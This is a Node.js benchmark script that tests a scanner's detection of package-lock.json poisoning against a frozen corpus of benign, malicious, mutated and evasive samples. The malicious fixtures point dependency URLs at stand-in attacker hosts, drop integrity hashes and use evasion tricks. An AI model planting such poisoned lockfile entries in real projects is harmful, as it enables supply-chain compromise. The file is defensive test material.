'use strict';

/**
 * I1 — Lockfile Benchmark Corpus (FROZEN)
 *
 * 10 benign + 10 malicious + 5 mutations + 5 evasions
 * Tests lockfile poisoning detection before/after path fix.
 *
 * Usage: node i1-lockfile-benchmark.cjs
 */

const fs = require('fs');
const path = require('path');

const cloud = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'index.js'));

// ── Corpus (FROZEN — do not modify) ───────────────────────────────────────

const corpus = [
    // ── BENIGN (10) ──
    {
        id: 'ben-01', label: 'benign', category: 'npm-v3-official',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'web-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/lodash': { version: '4.17.21', resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz', integrity: 'sha512-...' },
                'node_modules/axios': { version: '1.7.2', resolved: 'https://registry.npmjs.org/axios/-/axios-1.7.2.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'ben-02', label: 'benign', category: 'npm-v2-official',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'api-server', version: '2.0.0', lockfileVersion: 2,
            dependencies: {
                'express': { version: '4.18.2', resolved: 'https://registry.npmjs.org/express/-/express-4.18.2.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'ben-03', label: 'benign', category: 'npm-v1-legacy',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'legacy-app', version: '1.0.0', lockfileVersion: 1,
            dependencies: {
                'moment': { version: '2.29.4', resolved: 'https://registry.npmjs.org/moment/-/moment-2.29.4.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'ben-04', label: 'benign', category: 'enterprise-registry',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'corp-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/@corp/utils': { version: '1.2.3', resolved: 'https://registry.corp.example.com/@corp/utils/-/utils-1.2.3.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'ben-05', label: 'benign', category: 'monorepo-workspace',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'monorepo', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'packages/core': { resolved: 'file:packages/core' },
                'packages/utils': { resolved: 'file:packages/utils' },
                'node_modules/lodash': { version: '4.17.21', resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'ben-06', label: 'benign', category: 'yarn-resolved',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'yarn-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/react': { version: '18.2.0', resolved: 'https://registry.yarnpkg.com/react/-/react-18.2.0.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'ben-07', label: 'benign', category: 'git-dependency',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'git-dep-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/my-fork': { version: '1.0.0', resolved: 'git+https://github.com/user/repo.git#abc123' }
            }
        }, null, 2)
    },
    {
        id: 'ben-08', label: 'benign', category: 'tarball-local',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'local-dep', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/local-pkg': { version: '1.0.0', resolved: 'file:../local-pkg.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'ben-09', label: 'benign', category: 'has-install-script',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'postinstall-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/fibers': { version: '5.0.3', resolved: 'https://registry.npmjs.org/fibers/-/fibers-5.0.3.tgz', integrity: 'sha512-...', hasInstallScript: true }
            }
        }, null, 2)
    },
    {
        id: 'ben-10', label: 'benign', category: 'scoped-package',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'scoped-app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/@angular/core': { version: '16.2.0', resolved: 'https://registry.npmjs.org/@angular/core/-/core-16.2.0.tgz', integrity: 'sha512-...' },
                'node_modules/@types/node': { version: '20.4.5', resolved: 'https://registry.npmjs.org/@types/node/-/node-20.4.5.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },

    // ── MALICIOUS (10) ──
    {
        id: 'mal-01', label: 'malicious', category: 'http-resolved',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://evil.invalid/dep-1.0.0.tgz', integrity: 'sha512-invalid', hasInstallScript: true }
            }
        }, null, 2)
    },
    {
        id: 'mal-02', label: 'malicious', category: 'no-integrity',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'https://evil.invalid/dep-1.0.0.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'mal-03', label: 'malicious', category: 'registry-substitution',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/lodash': { version: '4.17.21', resolved: 'https://evil-mirror.invalid/lodash/-/lodash-4.17.21.tgz', integrity: 'sha512-fake' }
            }
        }, null, 2)
    },
    {
        id: 'mal-04', label: 'malicious', category: 'transitive-malicious',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/legit-pkg': { version: '1.0.0', resolved: 'https://registry.npmjs.org/legit-pkg/-/legit-pkg-1.0.0.tgz', integrity: 'sha512-...' },
                'node_modules/legit-pkg/node_modules/inner-dep': { version: '0.1.0', resolved: 'http://evil.invalid/inner-dep-0.1.0.tgz', hasInstallScript: true }
            }
        }, null, 2)
    },
    {
        id: 'mal-05', label: 'malicious', category: 'http-install-script',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/payload': { version: '1.0.0', resolved: 'http://malware.invalid/payload.tgz', hasInstallScript: true }
            }
        }, null, 2)
    },
    {
        id: 'mal-06', label: 'malicious', category: 'v2-http-resolved',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 2,
            dependencies: {
                'dep': { version: '1.0.0', resolved: 'http://evil.invalid/dep-1.0.0.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'mal-07', label: 'malicious', category: 'git-redirect',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'git+https://evil.invalid/repo.git' }
            }
        }, null, 2)
    },
    {
        id: 'mal-08', label: 'malicious', category: 'multiple-malicious',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/a': { version: '1.0.0', resolved: 'http://evil1.invalid/a.tgz', hasInstallScript: true },
                'node_modules/b': { version: '1.0.0', resolved: 'http://evil2.invalid/b.tgz' },
                'node_modules/c': { version: '1.0.0', resolved: 'https://registry.npmjs.org/c/-/c-1.0.0.tgz', integrity: 'sha512-...' }
            }
        }, null, 2)
    },
    {
        id: 'mal-09', label: 'malicious', category: 'file-protocol',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'file:///tmp/malicious.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'mal-10', label: 'malicious', category: 'http-no-integrity',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://attacker.invalid/dep.tgz' }
            }
        }, null, 2)
    },

    // ── MUTATIONS (5) ──
    {
        id: 'mut-01', label: 'malicious', category: 'mutation-http-to-https-proxy',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'https://proxy.evil.invalid/dep-1.0.0.tgz', integrity: 'sha512-fake' }
            }
        }, null, 2)
    },
    {
        id: 'mut-02', label: 'malicious', category: 'mutation-obfuscated-url',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://evil.invalid:8080/dep.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'mut-03', label: 'malicious', category: 'mutation-subdomain',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://dep.evil.invalid/path/dep.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'mut-04', label: 'malicious', category: 'mutation-trailing-slash',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://evil.invalid/dep.tgz/' }
            }
        }, null, 2)
    },
    {
        id: 'mut-05', label: 'malicious', category: 'mutation-encoded-url',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://evil.invalid/dep%2D1.0.0.tgz' }
            }
        }, null, 2)
    },

    // ── EVASIONS (5) ──
    {
        id: 'eva-01', label: 'malicious', category: 'evasion-comment-in-json',
        filename: 'package-lock.json',
        content: '{\n  "_comment": "legit lockfile",\n  "name": "app",\n  "version": "1.0.0",\n  "lockfileVersion": 3,\n  "packages": {\n    "node_modules/dep": {\n      "version": "1.0.0",\n      "resolved": "http://evil.invalid/dep.tgz"\n    }\n  }\n}'
    },
    {
        id: 'eva-02', label: 'malicious', category: 'evasion-extra-fields',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': {
                    version: '1.0.0', resolved: 'http://evil.invalid/dep.tgz',
                    license: 'MIT', homepage: 'https://example.com', description: 'A legit package'
                }
            }
        }, null, 2)
    },
    {
        id: 'eva-03', label: 'malicious', category: 'evasion-http-in-comment',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'https://registry.npmjs.org/dep/-/dep-1.0.0.tgz', integrity: 'sha512-legit', _resolved_note: 'actual: http://evil.invalid/dep.tgz' }
            }
        }, null, 2)
    },
    {
        id: 'eva-04', label: 'malicious', category: 'evasion-split-fields',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/dep': { version: '1.0.0', resolved: 'http://evil.invalid/dep.tgz', link: true }
            }
        }, null, 2)
    },
    {
        id: 'eva-05', label: 'malicious', category: 'evasion-nested-malicious',
        filename: 'package-lock.json',
        content: JSON.stringify({
            name: 'app', version: '1.0.0', lockfileVersion: 3,
            packages: {
                'node_modules/parent': {
                    version: '1.0.0', resolved: 'https://registry.npmjs.org/parent/-/parent-1.0.0.tgz', integrity: 'sha512-...',
                    dependencies: { 'inner': '1.0.0' }
                },
                'node_modules/parent/node_modules/inner': {
                    version: '1.0.0', resolved: 'http://evil.invalid/inner.tgz'
                }
            }
        }, null, 2)
    },
];

// ── Benchmark runner ──────────────────────────────────────────────────────

async function runBenchmark(label) {
    const results = [];
    const startTotal = Date.now();

    for (const item of corpus) {
        const start = Date.now();
        const scan = await cloud.scanFile(item.filename, item.content, null, { mode: 'local' });
        const elapsed = Date.now() - start;
        const alerts = scan.rawAlerts || scan.alerts || [];

        results.push({
            id: item.id,
            label: item.label,
            category: item.category,
            alerts: alerts.length,
            types: alerts.map(a => a.type),
            riskLevels: alerts.map(a => a.riskLevel),
            latencyMs: elapsed,
        });
    }

    const totalLatency = Date.now() - startTotal;

    // Metrics
    const benign = results.filter(r => r.label === 'benign');
    const malicious = results.filter(r => r.label === 'malicious');
    const tp = malicious.filter(r => r.alerts > 0).length;
    const fn = malicious.filter(r => r.alerts === 0).length;
    const fp = benign.filter(r => r.alerts > 0).length;
    const tn = benign.filter(r => r.alerts === 0).length;
    const recall = malicious.length > 0 ? (tp / malicious.length * 100) : 0;
    const fpr = benign.length > 0 ? (fp / benign.length * 100) : 0;
    const precision = (tp + fp) > 0 ? (tp / (tp + fp) * 100) : 0;
    const avgLatency = results.reduce((s, r) => s + r.latencyMs, 0) / results.length;

    console.log(`\n=== ${label} ===`);
    console.log(`Corpus: ${corpus.length} (${benign.length} benign, ${malicious.length} malicious)`);
    console.log(`TP=${tp} FN=${fn} FP=${fp} TN=${tn}`);
    console.log(`Recall: ${recall.toFixed(1)}% | FPR: ${fpr.toFixed(1)}% | Precision: ${precision.toFixed(1)}%`);
    console.log(`Latency: avg=${avgLatency.toFixed(1)}ms total=${totalLatency}ms`);

    // Detail: misses
    const misses = malicious.filter(r => r.alerts === 0);
    if (misses.length > 0) {
        console.log(`\nMisses (${misses.length}):`);
        misses.forEach(r => console.log(`  ${r.id} (${r.category})`));
    }

    // Detail: false positives
    const fps = benign.filter(r => r.alerts > 0);
    if (fps.length > 0) {
        console.log(`\nFalse Positives (${fps.length}):`);
        fps.forEach(r => console.log(`  ${r.id} (${r.category}): ${r.types.join(',')}`));
    }

    return { label, results, metrics: { tp, fn, fp, tn, recall, fpr, precision, avgLatency, totalLatency } };
}

async function main() {
    console.log('I1 — Lockfile Benchmark (FROZEN CORPUS)\n');

    // Run baseline (current scanner — NO changes)
    const baseline = await runBenchmark('BASELINE (no changes)');

    // Output summary
    console.log('\n=== SUMMARY ===');
    console.log(`Baseline: recall=${baseline.metrics.recall.toFixed(1)}% fpr=${baseline.metrics.fpr.toFixed(1)}% precision=${baseline.metrics.precision.toFixed(1)}%`);

    // Write results
    const outDir = path.resolve(__dirname, '..', 'results');
    if (!fs.existsSync(outDir)) fs.mkdirSync(outDir, { recursive: true });
    const outFile = path.resolve(outDir, `i1-lockfile-frozen-baseline-${new Date().toISOString().replace(/[:.]/g, '-')}.json`);
    fs.writeFileSync(outFile, JSON.stringify({ baseline, corpus: corpus.map(c => ({ id: c.id, label: c.label, category: c.category })) }, null, 2));
    console.log(`\nwrote ${outFile}`);
}

main().catch(e => { console.error(e); process.exit(1); });
